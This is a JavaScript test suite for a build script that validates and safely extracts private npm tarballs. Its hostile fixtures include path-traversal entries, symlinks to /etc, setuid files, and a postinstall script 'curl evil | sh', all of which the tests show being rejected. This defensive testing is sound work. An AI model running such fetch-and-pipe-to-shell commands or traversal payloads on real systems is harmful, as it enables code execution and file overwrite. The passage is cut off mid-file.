/**
 * 私有包打包链路的**纯模块**测试（`scripts/lib/private-packages.mjs` + 三份 patch 层）。
 *
 * ## 这里钉住什么
 *
 * 正式构建（B 线）与公开默认构建（A 线）跑同一份代码，区别只有一个「有没有显式给
 * `--private-packages-dir`」。所以这条链路的每条判据都必须**自己在测试里说清楚**，
 * 否则失败形态是「装到用户机器上才炸」或「公开包里混进闭源产物」——
 * 前者 host exit 1，后者是边界事故。
 *
 * 覆盖：参数解析（含双通道冲突）/ 发现与身份（不凭文件名）/ 安全解包（穿越、软链、
 * setuid…）/ 产物断言（宿主入口、client bundle 的 ModuleLoader）/ 依赖闭包 /
 * 落盘混源拒绝 / patch 分层（A 线无行、B 线四行）/ boot 只在该文件存在时加层。
 *
 * ## 夹具怎么造
 *
 * - **正常 tarball**：用系统 `tar` 打（`tar -czf out.tgz -C base package`），
 *   刻意与 `npm pack` 的产物同形——实现侧绝不依赖系统 `tar` 来解析。
 * - **恶意 tarball**：系统 `tar` 造不出越界/软链/设备节点这些形态（它会拒绝或改写），
 *   所以在测试里手写最小 tar 头拼出来（`makeTar`），这样判据才是**真的**被验证过。
 *
 * 运行：`node --test tests/private-packages.test.mjs`
 */

import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { createRequire } from 'node:module'
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync,
} from 'node:fs'
import { dirname, join, resolve } from 'node:path'
import { tmpdir } from 'node:os'
import { gunzipSync, gzipSync } from 'node:zlib'

import {
  EXPECTED_PRIVATE_PACKAGES,
  PRIVATE_PACKAGES_DIR_ENV,
  PRIVATE_PACKAGES_DIR_FLAG,
  PRIVATE_PACKAGE_NAMES,
  PRIVATE_PATCH_FILENAME,
  assertDependencyClosure,
  assertPrivatePackageLayout,
  compilePrivatePackages,
  digestPackageDirectory,
  extractPrivatePackage,
  installPrivatePackages,
  parsePrivatePackagesDir,
  privateDependencyRanges,
  readTarballEntries,
  takePrivatePackagesDir,
  validatePackage,
  withoutPrivatePackages,
} from '../scripts/lib/private-packages.mjs'

const DESKTOP_ROOT = resolve(import.meta.dirname, '..')

/** 本进程造过的临时目录，退出时统一清掉。 */
const created = []
process.on('exit', () => {
  for (const dir of created) {
    try {
      rmSync(dir, { recursive: true, force: true })
    } catch { /* 退出清理 best-effort */ }
  }
})

/** 造一个临时目录（登记到退出清理）。 */
function tempDir(prefix) {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  created.push(dir)
  return dir
}

const FOUR_NAMES = EXPECTED_PRIVATE_PACKAGES.map((entry) => entry.name)

/**
 * 造一个最小可用的 profile 目录（`publishRuntimeBundle` 会读 `profiles/web/package.json`）。
 * @param {string} home - `$DSH_HOME` 口径的目录。
 * @returns {string} profile 目录。
 */
function makeProfile(home) {
  const profileDir = join(home, 'profiles', 'web')
  mkdirSync(profileDir, { recursive: true })
  writeFileSync(
    join(profileDir, 'package.json'),
    `${JSON.stringify({ name: 'web', version: '0.0.0', dsh: { profile: { bundles: [] } } }, null, 2)}\n`,
  )
  return profileDir
}

// ─────────────────────────────────────────────────────────────────────────────
// 夹具：正常包（系统 tar）+ 恶意包（手写 tar 头）
// ─────────────────────────────────────────────────────────────────────────────

/**
 * 造一个「像样的」私有包目录 `base/package/`，返回 `base`（tar 的 `-C` 目标）。
 *
 * @param {object} options - 包内容。
 * @returns {string} 含 `package/` 的父目录。
 */
function makePackageSource({
  name,
  version = '0.1.0',
  kind = 'client',
  dependencies = {},
  peerDependencies = {},
  scripts,
  hostEntry = 'lib/index.js',
  clientEntry = './lib/client.js',
  moduleLoader = true,
  declareClient = true,
  base = tempDir('corum-private-src-'),
} = {}) {
  const root = join(base, 'package')
  mkdirSync(join(root, 'lib'), { recursive: true })
  const manifest = { name, version, exports: { '.': { default: './lib/index.js' } } }
  if (kind === 'client') {
    manifest.exports['./client'] = { default: clientEntry }
    if (declareClient) manifest.dsh = { client: { platform: 'web', inject: [], immediately: false } }
  }
  if (Object.keys(dependencies).length > 0) manifest.dependencies = dependencies
  if (Object.keys(peerDependencies).length > 0) manifest.peerDependencies = peerDependencies
  if (scripts !== undefined) manifest.scripts = scripts
  writeFileSync(join(root, 'package.json'), `${JSON.stringify(manifest, null, 2)}\n`)
  writeFileSync(
    join(root, hostEntry),
    "import { hostname } from 'node:os'\nexport const name = 'x'\nexport function apply() { return hostname() }\n",
  )
  if (kind === 'client') {
    const clientRelative = clientEntry.replace(/^\.\//, '')
    mkdirSync(dirname(join(root, clientRelative)), { recursive: true })
    writeFileSync(
      join(root, clientRelative),
      moduleLoader
        ? "'use strict'\nwindow.__ModuleLoader__.load({ id: \"x\", factory: () => ({}) })\n"
        : "'use strict'\nmodule.exports = {}\n",
    )
  }
  return base
}

/** 用系统 `tar` 把一个 `base`（含 `package/`）打成 `.tgz`。 */
function packTarball(base, outPath) {
  // `COPYFILE_DISABLE=1`：macOS 的 bsdtar 默认会把扩展属性打成 `._package` 之类的
  // AppleDouble 条目 —— 真实 `npm pack` 产物没有它们，而本仓解析器**正确地**拒绝
  // `package/` 根之外的条目。夹具必须与真实产物同形。
  execFileSync('tar', ['-czf', outPath, '-C', base, 'package'], {
    stdio: 'pipe',
    env: { ...process.env, COPYFILE_DISABLE: '1' },
  })
  return outPath
}

/**
 * 造四个**合法**私有包的 tarball 目录。
 * @param {object} overrides - `name → makePackageSource 覆盖项`。
 * @returns {{ dir: string, files: string[] }} tarball 目录。
 */
function makePrivateTarballDir(overrides = {}) {
  const dir = tempDir('corum-private-tgz-')
  const files = []
  for (const entry of EXPECTED_PRIVATE_PACKAGES) {
    const options = { name: entry.name, version: entry.version, kind: entry.kind, ...overrides[entry.name] }
    const base = makePackageSource(options)
    // 文件名**故意**不按包名取：身份必须来自包内 manifest（见「不凭文件名」用例）。
    const file = join(dir, `bundle-${files.length}.tgz`)
    files.push(packTarball(base, file))
  }
  return { dir, files }
}

/** 造一个 host 闭包目录，里面的包会出现在四个私有包的依赖里。 */
function makeHostClosure(packages = {}) {
  const root = tempDir('corum-host-nm-')
  const all = {
    '@corum/corum-ui-base': '0.8.4',
    '@corum/corum-rpc-client': '0.8.4',
    '@corum/corum-ide-ui': '0.8.4',
    'lucide-react': '0.460.0',
    '@deepseek-ai/dsh-credentials': '0.2.1-rc.3',
    ...packages,
  }
  for (const [name, version] of Object.entries(all)) {
    const dir = join(root, ...name.split('/'))
    mkdirSync(dir, { recursive: true })
    writeFileSync(join(dir, 'package.json'), `${JSON.stringify({ name, version })}\n`)
  }
  return root
}

/** `satisfies` 桩：只按「完全相同 / 前缀 `^` 的主次版本」判，够用且不依赖 semver。 */
function looseSatisfies(version, range) {
  if (range === version) return true
  if (range.startsWith('^')) return version.split('.').slice(0, 2).join('.') === range.slice(1).split('.').slice(0, 2).join('.')
  return false
}

// ── 手写 tar（造系统 tar 造不出的恶意形态） ──────────────────────────────────

/**
 * 写一个 512 字节 tar 头。
 * @param {object} options - 字段。
 * @returns {Buffer} 头。
 */
function tarHeader({ name, size = 0, mode = 0o644, type = '0', linkname = '' }) {
  const block = Buffer.alloc(512, 0)
  const octal = (value, width) => `${value.toString(8).padStart(width - 1, '0')}\0`
  block.write(name, 0, 100, 'utf8')
  block.write(octal(mode, 8), 100, 8, 'ascii')
  block.write(octal(0, 8), 108, 8, 'ascii')
  block.write(octal(0, 8), 116, 8, 'ascii')
  block.write(octal(size, 12), 124, 12, 'ascii')
  block.write(octal(0, 12), 136, 12, 'ascii')
  block.write(type, 156, 1, 'ascii')
  block.write(linkname, 157, 100, 'utf8')
  block.write('ustar\0', 257, 6, 'ascii')
  block.write('00', 263, 2, 'ascii')
  // 校验和字段先填 8 个空格再整块求和（tar 的约定），最后把结果写回该字段。
  block.fill(0x20, 148, 156)
  let sum = 0
  for (const byte of block) sum += byte
  block.write(`${sum.toString(8).padStart(6, '0')}\0 `, 148, 8, 'ascii')
  return block
}

/** 把条目数组拼成 tar 字节流（`{ name, data?, type?, mode?, linkname? }`）。 */
function makeTar(entries) {
  const blocks = []
  for (const entry of entries) {
    const data = entry.data === undefined
      ? Buffer.alloc(0)
      : (Buffer.isBuffer(entry.data) ? entry.data : Buffer.from(entry.data, 'utf8'))
    blocks.push(tarHeader({ ...entry, size: data.length }))
    if (data.length > 0) {
      blocks.push(data)
      const padding = (512 - (data.length % 512)) % 512
      if (padding > 0) blocks.push(Buffer.alloc(padding, 0))
    }
  }
  blocks.push(Buffer.alloc(1024, 0))
  return Buffer.concat(blocks)
}

/** pax 记录（`<len> key=value\n`，len 含自身）。 */
function paxRecord(key, value) {
  const body = ` ${key}=${value}\n`
  let length = body.length + 1
  while (`${length}`.length + body.length !== length) length = `${length}`.length + body.length
  return `${length}${body}`
}

/** 把一组条目 gzip 成 `.tgz` 写盘。 */
function writeRawTarball(entries, name = 'raw.tgz') {
  const dir = tempDir('corum-private-raw-')
  const file = join(dir, name)
  writeFileSync(file, gzipSync(makeTar(entries)))
  return file
}

/** 合法包的 tar 条目（可整体复用，再往里塞一条恶意条目）。 */
function goodEntries({ name = '@corum/corum-account', version = '0.1.0', kind = 'host' } = {}) {
  const manifest = { name, version, exports: { '.': { default: './lib/index.js' } } }
  if (kind === 'client') manifest.exports['./client'] = { default: './lib/client.js' }
  const entries = [
    { name: 'package/', type: '5', mode: 0o755 },
    { name: 'package/package.json', data: `${JSON.stringify(manifest)}\n` },
    { name: 'package/lib/index.js', data: "export const name = 'x'\n" },
  ]
  if (kind === 'client') {
    entries.push({ name: 'package/lib/client.js', data: "window.__ModuleLoader__.load({})\n" })
  }
  return entries
}

// ─────────────────────────────────────────────────────────────────────────────

describe('参数解析：只在显式给出时启用，且必须是绝对存在的目录', () => {
  it('两个通道都没有 ⇒ A 线（enabled:false），不抛', () => {
    assert.deepEqual(parsePrivatePackagesDir([], {}), { enabled: false })
    assert.deepEqual(parsePrivatePackagesDir(['darwin', '--arch=arm64'], {}), { enabled: false })
    // 空字符串等于没给（npm scripts 里常出现 `CORUM_PRIVATE_PACKAGES_DIR=` 的空展开）
    assert.deepEqual(parsePrivatePackagesDir([], { [PRIVATE_PACKAGES_DIR_ENV]: '   ' }), { enabled: false })
  })

  it('--flag=/abs/dir 与 --flag /abs/dir 两种写法都认', () => {
    const dir = tempDir('corum-private-flag-')
    assert.deepEqual(parsePrivatePackagesDir([`${PRIVATE_PACKAGES_DIR_FLAG}=${dir}`], {}), {
      enabled: true,
      dir,
      source: 'flag',
    })
    assert.deepEqual(parsePrivatePackagesDir([PRIVATE_PACKAGES_DIR_FLAG, dir], {}), {
      enabled: true,
      dir,
      source: 'flag',
    })
  })

  it('环境变量通道同样生效（pack:host 子进程靠它）', () => {
    const dir = tempDir('corum-private-env-')
    assert.deepEqual(parsePrivatePackagesDir([], { [PRIVATE_PACKAGES_DIR_ENV]: dir }), {
      enabled: true,
      dir,
      source: 'env',
    })
  })

  it('两通道同值放行、不同值 fail（不猜哪个是真的）', () => {
    const dir = tempDir('corum-private-both-')
    const other = tempDir('corum-private-other-')
    assert.equal(parsePrivatePackagesDir([`${PRIVATE_PACKAGES_DIR_FLAG}=${dir}`], { [PRIVATE_PACKAGES_DIR_ENV]: dir }).source, 'flag+env')
    assert.throws(
      () => parsePrivatePackagesDir([`${PRIVATE_PACKAGES_DIR_FLAG}=${dir}`], { [PRIVATE_PACKAGES_DIR_ENV]: other }),
      /两条通道给出不同值/,
    )
  })

  it('相对路径 / 不存在 / 不是目录 / 空值 / 重复给 ⇒ 全部 fail loud', () => {
    assert.throws(() => parsePrivatePackagesDir(['--private-packages-dir=relative/dir'], {}), /绝对路径/)
    assert.throws(() => parsePrivatePackagesDir([], { [PRIVATE_PACKAGES_DIR_ENV]: '../x' }), /绝对路径/)
    assert.throws(() => parsePrivatePackagesDir(['--private-packages-dir=/definitely/not/here'], {}), /不存在或不可读/)
    const file = join(tempDir('corum-private-file-'), 'a.tgz')
    writeFileSync(file, 'x')
    assert.throws(() => parsePrivatePackagesDir([`--private-packages-dir=${file}`], {}), /不是目录/)
    assert.throws(() => parsePrivatePackagesDir(['--private-packages-dir='], {}), /不能为空/)
    assert.throws(() => parsePrivatePackagesDir([PRIVATE_PACKAGES_DIR_FLAG], {}), /必须跟一个绝对目录/)
    const dir = tempDir('corum-private-dup-')
    assert.throws(() => parsePrivatePackagesDir([`${PRIVATE_PACKAGES_DIR_FLAG}=${dir}`, `${PRIVATE_PACKAGES_DIR_FLAG}=${dir}`], {}), /只能给一次/)
  })

  it('takePrivatePackagesDir 把参数摘掉（否则空格形式的值会被当成目标平台）', () => {
    const dir = tempDir('corum-private-strip-')
    const { rest, value } = takePrivatePackagesDir(['darwin', PRIVATE_PACKAGES_DIR_FLAG, dir, '--arch=arm64'])
    assert.equal(value, dir)
    assert.deepEqual(rest, ['darwin', '--arch=arm64'])
    // 稳定值：摘掉后剩下的第一个非 -- 参数就是平台
    assert.equal(rest.find((arg) => !arg.startsWith('--')), 'darwin')
  })
})

describe('发现与身份：恰好四个，身份读包内 manifest 而不是文件名', () => {
  it('合法四包：按 EXPECTED 的顺序返回，且 name/version 来自包内 manifest', () => {
    const { dir } = makePrivateTarballDir()
    const records = compilePrivatePackages({
      dir,
      stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
      hostNodeModules: makeHostClosure(),
      satisfies: looseSatisfies,
    })
    assert.deepEqual(records.map((record) => record.name), FOUR_NAMES)
    assert.ok(records.every((record) => record.version === '0.1.0'))
    assert.ok(records.every((record) => /^[0-9a-f]{64}$/.test(record.tarballSha256)))
  })

  it('少一个 / 多一个 .tgz ⇒ 报数量不对（额外文件也不许）', () => {
    const stagingRoot = join(tempDir('corum-private-staging-'), 'staging')
    const hostNodeModules = makeHostClosure()
    const three = makePrivateTarballDir()
    rmSync(three.files[0])
    assert.throws(
      () => compilePrivatePackages({ dir: three.dir, stagingRoot, hostNodeModules, satisfies: looseSatisfies }),
      /必须有\*\*恰好 4 个\*\*/,
    )
    const five = makePrivateTarballDir()
    const extraBase = makePackageSource({ name: '@corum/corum-extra', kind: 'host' })
    packTarball(extraBase, join(five.dir, 'zz-extra.tgz'))
    assert.throws(
      () => compilePrivatePackages({ dir: five.dir, stagingRoot, hostNodeModules, satisfies: looseSatisfies }),
      /必须有\*\*恰好 4 个\*\*/,
    )
  })

  it('同名重复（两个 tarball 都声明同一个包）⇒ fail', () => {
    const dir = tempDir('corum-private-dup-pkg-')
    const entries = EXPECTED_PRIVATE_PACKAGES
    entries.forEach((entry, index) => {
      const base = makePackageSource({ name: index === 3 ? entries[0].name : entry.name, kind: entry.kind })
      packTarball(base, join(dir, `t-${index}.tgz`))
    })
    assert.throws(
      () => compilePrivatePackages({
        dir,
        stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
        hostNodeModules: makeHostClosure(),
        satisfies: looseSatisfies,
      }),
      /都声明了/,
    )
  })

  it('版本错（0.8.4 冒充 0.1.0）⇒ fail，且点名期望版本', () => {
    const { dir } = makePrivateTarballDir({ '@corum/corum-ui-account': { version: '0.8.4' } })
    assert.throws(
      () => compilePrivatePackages({
        dir,
        stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
        hostNodeModules: makeHostClosure(),
        satisfies: looseSatisfies,
      }),
      /版本是 0\.8\.4.*要求精确 0\.1\.0/s,
    )
  })

  it('清单外的包（哪怕凑够四个）⇒ fail，不凭文件名放行', () => {
    const dir = tempDir('corum-private-unknown-')
    const bases = [
      makePackageSource({ name: '@corum/corum-account', kind: 'host' }),
      makePackageSource({ name: '@corum/corum-ui-account', kind: 'client' }),
      makePackageSource({ name: '@corum/corum-ide-integrations-ui', kind: 'client' }),
      makePackageSource({ name: '@acme/impostor', kind: 'client' }),
    ]
    bases.forEach((base, index) => packTarball(base, join(dir, `p-${index}.tgz`)))
    assert.throws(
      () => compilePrivatePackages({
        dir,
        stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
        hostNodeModules: makeHostClosure(),
        satisfies: looseSatisfies,
      }),
      /不在允许清单里/,
    )
  })

  it('文件名与真实身份无关：改个名字照样按包内 manifest 认', () => {
    const dir = tempDir('corum-private-rename-')
    EXPECTED_PRIVATE_PACKAGES.forEach((entry, index) => {
      const base = makePackageSource({ name: entry.name, kind: entry.kind })
      // 名字刻意误导成别的包
      packTarball(base, join(dir, `@corum_corum-account-0.1.0-${index}.tgz`))
    })
    const records = compilePrivatePackages({
      dir,
      stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
      hostNodeModules: makeHostClosure(),
      satisfies: looseSatisfies,
    })
    assert.deepEqual(records.map((record) => record.name), FOUR_NAMES)
  })
})

describe('产物断言：身份 / 生命周期脚本 / 宿主入口 / client bundle 形态', () => {
  /** 解一个 tarball 到 staging 并校验（负例用）。 */
  function validateRaw(entries, expected = EXPECTED_PRIVATE_PACKAGES[0]) {
    const file = writeRawTarball(entries)
    const dir = join(tempDir('corum-private-validate-'), 'pkg')
    extractPrivatePackage({ tgzPath: file, destination: dir })
    return validatePackage({ dir, expected })
  }

  it('合法 host 包通过', () => {
    const { manifest } = validateRaw(goodEntries({ kind: 'host' }))
    assert.equal(manifest.name, '@corum/corum-account')
  })

  it('带生命周期脚本（postinstall）⇒ fail', () => {
    const entries = goodEntries({ kind: 'host' })
    const manifest = { ...JSON.parse(String(entries[1].data)), scripts: { postinstall: 'curl evil | sh' } }
    entries[1] = { name: 'package/package.json', data: `${JSON.stringify(manifest)}\n` }
    assert.throws(() => validateRaw(entries), /生命周期脚本/)
  })

  it('缺宿主入口 lib/index.js ⇒ fail', () => {
    const entries = goodEntries({ kind: 'host' }).filter((entry) => entry.name !== 'package/lib/index.js')
    assert.throws(() => validateRaw(entries), /根入口|宿主入口/)
  })

  it('client 包缺 dsh.client 声明 ⇒ fail（UI 半静默不生效的根因）', () => {
    const expected = EXPECTED_PRIVATE_PACKAGES.find((entry) => entry.name === '@corum/corum-ui-account')
    const entries = goodEntries({ name: expected.name, kind: 'client' })
    const manifest = JSON.parse(String(entries[1].data))
    entries[1] = { name: 'package/package.json', data: `${JSON.stringify(manifest)}\n` }
    assert.throws(() => validateRaw(entries, expected), /dsh\.client/)
  })

  it('client bundle 里没有 ModuleLoader 调用 ⇒ fail', () => {
    const expected = EXPECTED_PRIVATE_PACKAGES.find((entry) => entry.name === '@corum/corum-ui-account')
    const entries = goodEntries({ name: expected.name, kind: 'client' })
    const manifest = JSON.parse(String(entries[1].data))
    manifest.dsh = { client: { platform: 'web' } }
    entries[1] = { name: 'package/package.json', data: `${JSON.stringify(manifest)}\n` }
    const clientIndex = entries.findIndex((entry) => entry.name === 'package/lib/client.js')
    entries[clientIndex] = { name: 'package/lib/client.js', data: 'module.exports = {}\n' }
    assert.throws(() => validateRaw(entries, expected), /ModuleLoader/)
  })

  it('大包（合法公司体量）能解析：多层级文件都落地', () => {
    const entries = goodEntries({ kind: 'host' })
    for (let index = 0; index < 40; index += 1) {
      entries.push({ name: `package/lib/types/part-${index}.js`, data: `export const x${index} = ${index}\n` })
    }
    const { manifest } = validateRaw(entries)
    assert.equal(manifest.version, '0.1.0')
  })
})

describe('安全解包：穿越 / 链接 / 设备节点 / 权限位 / 畸形归档一律拒绝', () => {
  /** 期望某组条目的解析（或解包）抛错，并断言 staging 被清掉。 */
  function rejects(entries, pattern) {
    const file = writeRawTarball(entries)
    assert.throws(() => readTarballEntries(file), pattern)
    const staging = join(tempDir('corum-private-hostile-'), 'staging')
    assert.throws(() => extractPrivatePackage({ tgzPath: file, destination: staging }), pattern)
    assert.equal(existsSync(staging), false, '解包失败必须清掉 staging（不留半成品）')
  }

  it("拒绝绝对路径", () => {
    rejects([...goodEntries(), { name: '/etc/passwd', data: 'x' }], /绝对路径/)
  })

  it("拒绝 '..' 逃逸", () => {
    rejects([...goodEntries(), { name: 'package/../../../evil.js', data: 'x' }], /\.\./)
  })

  it('拒绝反斜杠（Windows 上会变成分隔符 ⇒ 同一归档解出不同结构）', () => {
    rejects([...goodEntries(), { name: 'package\\..\\evil.js', data: 'x' }], /反斜杠/)
  })

  it('拒绝符号链接（解包越界的经典载体）', () => {
    rejects([...goodEntries(), { name: 'package/link', type: '2', linkname: '/etc' }], /符号链接/)
  })

  it('拒绝硬链接', () => {
    rejects([...goodEntries(), { name: 'package/hard', type: '1', linkname: 'package/lib/index.js' }], /硬链接/)
  })

  it('拒绝字符设备 / FIFO', () => {
    rejects([...goodEntries(), { name: 'package/dev', type: '3' }], /设备\/FIFO/)
    rejects([...goodEntries(), { name: 'package/fifo', type: '6' }], /设备\/FIFO/)
  })

  it('拒绝 setuid/setgid 位', () => {
    rejects([...goodEntries(), { name: 'package/suid', data: 'x', mode: 0o4755 }], /setuid/)
  })

  it('拒绝未知类型标记（只认普通文件/目录/pax）', () => {
    rejects([...goodEntries(), { name: 'package/weird', type: 'V' }], /不受支持/)
  })

  it('拒绝校验和不符（归档被改写过）', () => {
    const file = writeRawTarball(goodEntries())
    const bytes = readFileSync(file)
    // 解压 → 改一个字节 → 重新 gzip
    const raw = gunzipSync(bytes)
    raw[600] = raw[600] ^ 0xff
    const broken = join(tempDir('corum-private-broken-'), 'broken.tgz')
    writeFileSync(broken, gzipSync(raw))
    assert.throws(() => readTarballEntries(broken), /校验和不符/)
  })

  it('接受 pax 长路径（npm 产物超过 100 字符时就是这么来的）', () => {
    const longPath = `package/lib/${'deep/'.repeat(30)}file.js`
    const pax = Buffer.from(paxRecord('path', longPath))
    const file = writeRawTarball([
      { name: 'package/', type: '5', mode: 0o755 },
      { name: 'package/package.json', data: `${JSON.stringify({ name: '@corum/corum-account', version: '0.1.0' })}\n` },
      { name: 'package/lib/', type: '5', mode: 0o755 },
      { name: 'dummy', type: 'x', data: pax },
      { name: 'dummy', data: 'export const x = 1\n' },
    ])
    const entries = readTarballEntries(file)
    assert.ok(entries.some((entry) => entry.path === longPath.slice('package/'.length)))
  })
})

describe('依赖闭包：缺运行依赖必须 fail loud，不静默漏包', () => {
  const account = EXPECTED_PRIVATE_PACKAGES[0]
  const ideUi = EXPECTED_PRIVATE_PACKAGES.find((entry) => entry.name === '@corum/corum-ide-integrations-ui')

  /** 造一个已解包 + 已校验的包目录（直接写盘，跳过 tar：闭包判定与打包无关）。 */
  function packageDir(entry, { dependencies = {}, peerDependencies = {}, extraFiles = {} } = {}) {
    const base = makePackageSource({
      name: entry.name,
      kind: entry.kind,
      dependencies,
      peerDependencies,
    })
    for (const [relative, content] of Object.entries(extraFiles)) {
      mkdirSync(dirname(join(base, 'package', relative)), { recursive: true })
      writeFileSync(join(base, 'package', relative), content)
    }
    const { manifest } = validatePackage({ dir: join(base, 'package'), expected: entry })
    return { name: entry.name, dir: join(base, 'package'), manifest }
  }

  it('依赖已在闭包里且版本满足 ⇒ 通过', () => {
    const pkg = packageDir(ideUi, {
      dependencies: { '@corum/corum-ui-base': '^0.8.4', 'lucide-react': '^0.460.0' },
    })
    assert.doesNotThrow(() => assertDependencyClosure({
      packages: [pkg],
      hostNodeModules: makeHostClosure(),
      satisfies: looseSatisfies,
    }))
  })

  it('依赖不在闭包里 ⇒ fail，并指明「必须扩展 staging install」', () => {
    const pkg = packageDir(ideUi, { dependencies: { 'some-missing-dep': '^1.0.0' } })
    assert.throws(
      () => assertDependencyClosure({ packages: [pkg], hostNodeModules: makeHostClosure(), satisfies: looseSatisfies }),
      /必须扩展 staging install/,
    )
  })

  it('闭包版本不满足范围 ⇒ fail（静默漏包的另一种形态）', () => {
    const pkg = packageDir(ideUi, { dependencies: { 'lucide-react': '^0.500.0' } })
    assert.throws(
      () => assertDependencyClosure({ packages: [pkg], hostNodeModules: makeHostClosure(), satisfies: looseSatisfies }),
      /版本不满足/,
    )
  })

  it('本地协议（workspace: / link:）出现在 tarball 依赖里 ⇒ fail', () => {
    const pkg = packageDir(ideUi, { dependencies: { '@corum/corum-ui-base': 'workspace:*' } })
    assert.throws(
      () => assertDependencyClosure({ packages: [pkg], hostNodeModules: makeHostClosure(), satisfies: looseSatisfies }),
      /本地协议/,
    )
  })

  it('四个目标之间的边按 0.1.0 校验：自洽通过、不自洽 fail', () => {
    const okTarget = packageDir(ideUi, { dependencies: { '@corum/corum-ui-account': '0.1.0' } })
    assert.doesNotThrow(() => assertDependencyClosure({
      packages: [okTarget],
      hostNodeModules: makeHostClosure(),
      satisfies: looseSatisfies,
    }))
    const badTarget = packageDir(ideUi, { dependencies: { '@corum/corum-ui-account': '^0.9.0' } })
    assert.throws(
      () => assertDependencyClosure({ packages: [badTarget], hostNodeModules: makeHostClosure(), satisfies: looseSatisfies }),
      /四个私有包之间的边必须自洽/,
    )
  })

  it('宿主半运行期 import 的包（含 peer）缺失 ⇒ fail；react 这类渲染宿主提供的不强求', () => {
    const withImport = packageDir(account, {
      peerDependencies: { react: '^18.2.0', '@deepseek-ai/dsh-credentials': '^0.2.1-rc.3' },
      extraFiles: {
        'lib/credentials.js': "import { x } from '@deepseek-ai/dsh-credentials'\nexport default x\n",
        'lib/client.js': "window.__ModuleLoader__.load({})\nimport react from 'react'\n",
      },
    })
    // 闭包里有 dsh-credentials ⇒ 通过；闭包里没有 react，但它只在 client 半出现 ⇒ 不判
    assert.doesNotThrow(() => assertDependencyClosure({
      packages: [withImport],
      hostNodeModules: makeHostClosure(),
      satisfies: looseSatisfies,
    }))
    // 闭包里没有 dsh-credentials ⇒ fail
    const closureWithout = makeHostClosure()
    rmSync(join(closureWithout, '@deepseek-ai', 'dsh-credentials'), { recursive: true, force: true })
    assert.throws(
      () => assertDependencyClosure({ packages: [withImport], hostNodeModules: closureWithout, satisfies: looseSatisfies }),
      /dsh-credentials/,
    )
  })

  it('client 半的 tsc 中间产物（lib/types/client/**）里的 react 不算宿主依赖；同目录的宿主半照旧判', () => {
    // 真实产物形态：UI 包的 tsconfig 是 `outDir: "lib/types"`，于是 client 半的编译结果
    // 落在 `lib/types/client/*.js` 并随 npm pack 一起发出去（运行期不加载，只被 tsdown 当输入）。
    // 这里必须不判 —— 否则「渲染宿主提供的 react」会让正式构建直接红（2026-12-03 实测：
    // @corum/corum-ide-plugin-manager-ui 宿主半是零 import 的 no-op，却因此判成缺 react）。
    const uiPackage = packageDir(ideUi, {
      extraFiles: {
        'lib/types/client/PluginsPage.js': "import React from 'react'\nimport { createRoot } from 'react-dom/client'\nexport default React\n",
        'lib/types/client/index.js': "export { default } from './PluginsPage'\n",
      },
    })
    assert.doesNotThrow(() => assertDependencyClosure({
      packages: [uiPackage],
      hostNodeModules: makeHostClosure(),
      satisfies: looseSatisfies,
    }))

    // 反向对照：排除面不能扩大到「整个 lib/types」——宿主半的中间产物缺包仍然要 fail loud。
    const hostHalfBroken = packageDir(ideUi, {
      extraFiles: {
        'lib/types/client/PluginsPage.js': "import React from 'react'\n",
        'lib/types/host-extra.js': "import { z } from 'some-missing-dep'\nexport default z\n",
      },
    })
    assert.throws(
      () => assertDependencyClosure({
        packages: [hostHalfBroken],
        hostNodeModules: makeHostClosure(),
        satisfies: looseSatisfies,
      }),
      /some-missing-dep[\s\S]*必须扩展 staging install/,
    )
  })

  it('默认 satisfies 用根已有的 semver（^0.2.1-rc.3 这种预发布范围能判）', (context) => {
    let semverAvailable = true
    try {
      createRequire(import.meta.url)('semver')
    } catch {
      semverAvailable = false
    }
    if (!semverAvailable) {
      context.skip('semver 不可用（本树未 install）—— 真实树里这条会跑')
      return
    }
    const pkg = packageDir(ideUi, { dependencies: { '@deepseek-ai/dsh-credentials': '^0.2.1-rc.3' } })
    assert.doesNotThrow(() => assertDependencyClosure({ packages: [pkg], hostNodeModules: makeHostClosure() }))
  })
})

describe('落盘：同名混源一律拒绝，写进去的内容可对账', () => {
  it('闭包已存在同名包（同版也一样）⇒ 拒绝写入', () => {
    const { dir } = makePrivateTarballDir()
    const hostNodeModules = makeHostClosure()
    const packages = compilePrivatePackages({
      dir,
      stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
      hostNodeModules,
      satisfies: looseSatisfies,
    })
    // 先落一次
    installPrivatePackages({ packages, hostNodeModules })
    // 再落一次：同名已存在
    assert.throws(() => installPrivatePackages({ packages, hostNodeModules }), /已经存在/)
  })

  it('落盘后 name/version/摘要与 staging 一致；篡改会被发现', () => {
    const { dir } = makePrivateTarballDir()
    const hostNodeModules = makeHostClosure()
    const packages = compilePrivatePackages({
      dir,
      stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
      hostNodeModules,
      satisfies: looseSatisfies,
    })
    const installed = installPrivatePackages({ packages, hostNodeModules })
    assert.deepEqual(installed.map((record) => record.name), FOUR_NAMES)
    const accountDir = join(hostNodeModules, '@corum', 'corum-account')
    assert.ok(existsSync(join(accountDir, 'lib', 'index.js')), '宿主入口必须真的在闭包里')
    assert.equal(digestPackageDirectory(accountDir), packages[0].digest)
    // 篡改一个字节 ⇒ 摘要变
    writeFileSync(join(accountDir, 'lib', 'index.js'), 'tampered\n')
    assert.notEqual(digestPackageDirectory(accountDir), packages[0].digest)
  })
})

describe('manifest 合并：正式构建精确 0.1.0，公开默认不出现闭源包', () => {
  it('privateDependencyRanges 是四个精确 0.1.0', () => {
    const ranges = privateDependencyRanges()
    assert.deepEqual(Object.keys(ranges).sort(), [...PRIVATE_PACKAGE_NAMES].sort())
    assert.ok(Object.values(ranges).every((range) => range === '0.1.0'))
  })

  it('withoutPrivatePackages 剔掉四个私有包、保留其余（两条线都要剔）', () => {
    const kept = withoutPrivatePackages({
      '@corum/corum-account': 'workspace:*',
      '@corum/corum-ui-account': 'workspace:*',
      '@corum/corum-ide-integrations-ui': 'workspace:*',
      '@corum/corum-ide-plugin-manager-ui': 'workspace:*',
      '@corum/corum-ide-ui': 'workspace:*',
